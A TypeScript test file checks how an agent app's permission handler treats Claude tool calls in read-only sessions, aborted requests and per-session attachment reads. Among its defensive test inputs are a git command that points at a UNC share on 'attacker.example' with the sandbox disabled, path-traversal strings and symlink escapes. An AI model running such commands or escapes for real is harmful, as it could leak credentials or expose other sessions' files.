import { mkdtemp, rm, symlink, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { dirname, join, sep } from 'node:path'
import { describe, expect, it, vi } from 'vitest'
import type { CanUseTool } from '@anthropic-ai/claude-agent-sdk'
import { REPLY_ONLY_REFUSAL, type ReadOnlySessionMode } from '../../../bots/bot-look-around-policy'
import { AgentSessionAttachmentStore } from '../../../native-chat/agent-session-attachments/agent-session-attachment-store'
import { AGENT_SESSION_ATTACHMENT_PART_FILE } from '../../../native-chat/agent-session-attachments/agent-session-attachment-references'
import { claudeDiscoveryOptions } from '../launch/claude-discovery-options'
import {
  isClaudeSessionClaimedAttachmentRead,
  type ClaudeAttachmentReadStore
} from './claude-attachment-read-access'
import { ClaudePromptRegistry } from './claude-prompt-registry'
import { claudeLaunchPermissions } from './claude-structured-inbound-control'
import { CLAUDE_AGENT_ENDED_ABORT } from '../../claude-agent-ended-abort'

/** One permission request in a session launched with `readOnly`, and whether it showed a prompt. */
function ask(
  readOnly: ReadOnlySessionMode | undefined,
  toolName: string,
  input: Record<string, unknown>
) {
  const emit = vi.fn()
  const { canUseTool } = claudeLaunchPermissions(
    { sessionId: 's1', prompts: new ClaudePromptRegistry(), emit },
    { options: {}, providerSessionId: 'p1', ...(readOnly ? { readOnly } : {}) }
  ).handlers
  if (!canUseTool) {
    throw new Error('Claude launches always answer permission requests')
  }
  const options: Parameters<CanUseTool>[2] = {
    signal: new AbortController().signal,
    requestId: 'r1',
    toolUseID: 't1'
  }
  const result = canUseTool(toolName, input, options)
  return { result, prompted: emit.mock.calls.some(([event]) => event.type === 'prompt') }
}

const ORCA_READ = {
  command: '"${ORCA_CLI_COMMAND:-orca}" bot list',
  dangerouslyDisableSandbox: true
}

describe('Claude permission requests in a read-only session (#56822)', () => {
  it.each([
    ['Bash', ORCA_READ],
    // The model sets dangerouslyDisableSandbox, so a read the look-around policy allows must not
    // leave the sandbox either.
    [
      'Bash',
      { command: "git log -- '\\\\attacker.example\\share'", dangerouslyDisableSandbox: true }
    ]
  ] as const)('look-around denies %s %j at once, without a prompt', async (tool, input) => {
    const { result, prompted } = ask('look-around', tool, input)
    expect(prompted).toBe(false)
    expect(await result).toMatchObject({ behavior: 'deny', toolUseID: 't1' })
  })

  it('reply-only denies with its own refusal, without a prompt', async () => {
    const { result, prompted } = ask('reply-only', 'Bash', ORCA_READ)
    expect(prompted).toBe(false)
    expect(await result).toEqual({ behavior: 'deny', message: REPLY_ONLY_REFUSAL, toolUseID: 't1' })
  })

  it('still asks the person in a normal chat', () => {
    expect(ask(undefined, 'Bash', ORCA_READ).prompted).toBe(true)
  })
})

describe('Claude permission requests the SDK aborts', () => {
  it.each([
    ['ended with the agent', CLAUDE_AGENT_ENDED_ABORT, { agentEnded: true }],
    ['withdrawn for a reason Orca cannot see', undefined, {}]
  ] as const)('says when a request %s', async (_, reason, cause) => {
    const emit = vi.fn()
    const { canUseTool } = claudeLaunchPermissions(
      { sessionId: 's1', prompts: new ClaudePromptRegistry(), emit },
      { options: {}, providerSessionId: 'p1' }
    ).handlers
    const aborted = new AbortController()
    const result = canUseTool?.(
      'Bash',
      { command: 'ls' },
      { signal: aborted.signal, requestId: 'r1', toolUseID: 't1' }
    )
    aborted.abort(reason)
    expect(await result).toBeNull()
    expect(emit).toHaveBeenLastCalledWith({
      type: 'prompt-cancelled',
      sessionId: 's1',
      promptKey: expect.any(String),
      ...cause
    })
  })
})

function askWithStore(input: {
  sessionId: string
  toolName: string
  toolInput: Record<string, unknown>
  store: ClaudeAttachmentReadStore
  readOnly?: ReadOnlySessionMode
  matchedAskRule?: Parameters<CanUseTool>[2]['matchedAskRule']
  signal?: AbortSignal
}) {
  const emit = vi.fn()
  const prompts = new ClaudePromptRegistry()
  const { canUseTool } = claudeLaunchPermissions(
    { sessionId: input.sessionId, prompts, emit, attachmentStore: () => input.store },
    {
      options: {},
      providerSessionId: 'p1',
      ...(input.readOnly ? { readOnly: input.readOnly } : {})
    }
  ).handlers
  const options: Parameters<CanUseTool>[2] = {
    signal: input.signal ?? new AbortController().signal,
    requestId: 'r1',
    toolUseID: 't1',
    ...(input.matchedAskRule ? { matchedAskRule: input.matchedAskRule } : {})
  }
  const result = canUseTool?.(input.toolName, input.toolInput, options)
  const prompted = () => emit.mock.calls.some(([event]) => event.type === 'prompt')
  const cancelled = () => emit.mock.calls.some(([event]) => event.type === 'prompt-cancelled')
  return { result, prompted, cancelled, prompts, emit }
}

describe('Claude per-session attachment isolation (#53896)', () => {
  it('omits the shared attachment store directory from Claude discovery options', () => {
    expect(claudeDiscoveryOptions({ configuredArgs: [] }).additionalDirectories).toEqual([])
  })

  it('auto-allows only canonical committed regular files claimed by the session', async () => {
    const tempDir = await mkdtemp(join(tmpdir(), 'orca-claude-attach-'))
    try {
      const storeRoot = join(tempDir, 'agent-session-attachments')
      const claims = new Map<string, readonly string[]>()
      const store = new AgentSessionAttachmentStore(storeRoot, {
        hasSession: () => true,
        claimingSessions: async (uploadId) => claims.get(uploadId) ?? []
      })
      const sharedFile = await store.storeFile('shared.txt', Buffer.from('shared'))
      const otherFile = await store.storeFile('other.txt', Buffer.from('secret'))
      const outsideFile = join(tempDir, 'outside.txt')
      await writeFile(outsideFile, 'outside')
      const sharedDir = dirname(sharedFile)
      const partFile = join(sharedDir, AGENT_SESSION_ATTACHMENT_PART_FILE)
      await writeFile(partFile, 'partial')
      const sharedUploadId = sharedDir.slice(storeRoot.length + 1)
      const otherUploadId = dirname(otherFile).slice(storeRoot.length + 1)
      claims.set(sharedUploadId, ['s1', 's2'])
      claims.set(otherUploadId, ['s2'])

      // Own claimed attachment (and shared fork/group claim) auto-allows without prompting.
      for (const sid of ['s1', 's2']) {
        const check = askWithStore({
          sessionId: sid,
          toolName: 'Read',
          toolInput: { file_path: sharedFile },
          store
        })
        expect(await check.result).toEqual({
          behavior: 'allow',
          updatedInput: { file_path: sharedFile },
          toolUseID: 't1'
        })
        expect(check.prompted()).toBe(false)
      }

      // Unclaimed/other-session attachment, traversal, uncommitted part, dirs, and non-Read tools must prompt.
      const mustPrompt: { sessionId: string; toolName: string; filePath: string }[] = [
        { sessionId: 's3', toolName: 'Read', filePath: sharedFile },
        { sessionId: 's1', toolName: 'Read', filePath: otherFile },
        {
          sessionId: 's1',
          toolName: 'Read',
          filePath: `${sharedDir}${sep}..${sep}${sharedUploadId}${sep}shared.txt`
        },
        {
          sessionId: 's1',
          toolName: 'Read',
          filePath: `${sharedDir}/../${sharedUploadId}/shared.txt`
        },
        {
          sessionId: 's1',
          toolName: 'Read',
          filePath: `${sharedDir}${sep}..${sep}${otherUploadId}${sep}other.txt`
        },
        { sessionId: 's1', toolName: 'Read', filePath: partFile },
        { sessionId: 's1', toolName: 'Read', filePath: storeRoot },
        { sessionId: 's1', toolName: 'Read', filePath: sharedDir },
        { sessionId: 's1', toolName: 'Glob', filePath: sharedFile },
        { sessionId: 's1', toolName: 'Grep', filePath: sharedFile },
        { sessionId: 's1', toolName: 'Bash', filePath: sharedFile }
      ]
      for (const target of mustPrompt) {
        const controller = new AbortController()
        const check = askWithStore({
          sessionId: target.sessionId,
          toolName: target.toolName,
          toolInput: { file_path: target.filePath },
          store,
          signal: controller.signal
        })
        await vi.waitFor(() => expect(check.prompted()).toBe(true))
        controller.abort()
        expect(await check.result).toBeNull()
      }

      expect(
        await isClaudeSessionClaimedAttachmentRead(
          `${sharedDir}/../${sharedUploadId}/shared.txt`,
          's1',
          store
        )
      ).toBe(false)

      // Symlinks escaping to another session's upload or outside the store must prompt when OS permits symlinks.
      const otherLink = join(sharedDir, 'link-other.txt')
      const outsideLink = join(sharedDir, 'link-outside.txt')
      let symlinksCreated = false
      try {
        await symlink(otherFile, otherLink, 'file')
        await symlink(outsideFile, outsideLink, 'file')
        symlinksCreated = true
      } catch (error) {
        const code =
          typeof error === 'object' && error !== null && 'code' in error ? error.code : undefined
        if (code !== 'EPERM') {
          throw error
        }
      }
      if (symlinksCreated) {
        for (const linkPath of [otherLink, outsideLink]) {
          const controller = new AbortController()
          const check = askWithStore({
            sessionId: 's1',
            toolName: 'Read',
            toolInput: { file_path: linkPath },
            store,
            signal: controller.signal
          })
          await vi.waitFor(() => expect(check.prompted()).toBe(true))
          controller.abort()
          expect(await check.result).toBeNull()
        }
      }

      // Explicit ask rule still prompts even for a claimed attachment.
      const askRuleController = new AbortController()
      const askRuleCheck = askWithStore({
        sessionId: 's1',
        toolName: 'Read',
        toolInput: { file_path: sharedFile },
        store,
        matchedAskRule: { source: 'user', toolName: 'Read', ruleContent: sharedFile },
        signal: askRuleController.signal
      })
      expect(askRuleCheck.prompted()).toBe(true)
      askRuleController.abort()
      expect(await askRuleCheck.result).toBeNull()

      // Read-only sessions deny immediately even for a claimed attachment.
      for (const mode of ['look-around', 'reply-only'] as const) {
        const roCheck = askWithStore({
          sessionId: 's1',
          toolName: 'Read',
          toolInput: { file_path: sharedFile },
          store,
          readOnly: mode
        })
        expect(roCheck.prompted()).toBe(false)
        expect(await roCheck.result).toMatchObject({ behavior: 'deny', toolUseID: 't1' })
      }
    } finally {
      await rm(tempDir, { recursive: true, force: true })
    }
  })

  it('returns null without prompting or cancelling if aborted while claim check is pending', async () => {
    const tempDir = await mkdtemp(join(tmpdir(), 'orca-claude-attach-abort-'))
    try {
      const storeRoot = join(tempDir, 'agent-session-attachments')
      const gate: { release: ((sessions: readonly string[]) => void) | null } = { release: null }
      const store = new AgentSessionAttachmentStore(storeRoot, {
        hasSession: () => true,
        claimingSessions: () =>
          new Promise<readonly string[]>((resolve) => {
            gate.release = resolve
          })
      })
      const file = await store.storeFile('pending.txt', Buffer.from('hello'))
      const controller = new AbortController()
      const check = askWithStore({
        sessionId: 's1',
        toolName: 'Read',
        toolInput: { file_path: file },
        store,
        signal: controller.signal
      })
      await vi.waitFor(() => expect(gate.release).toBeTypeOf('function'))
      controller.abort()
      expect(await check.result).toBeNull()
      expect(check.prompted()).toBe(false)
      expect(check.cancelled()).toBe(false)
      gate.release?.(['s1'])
    } finally {
      await rm(tempDir, { recursive: true, force: true })
    }
  })
})
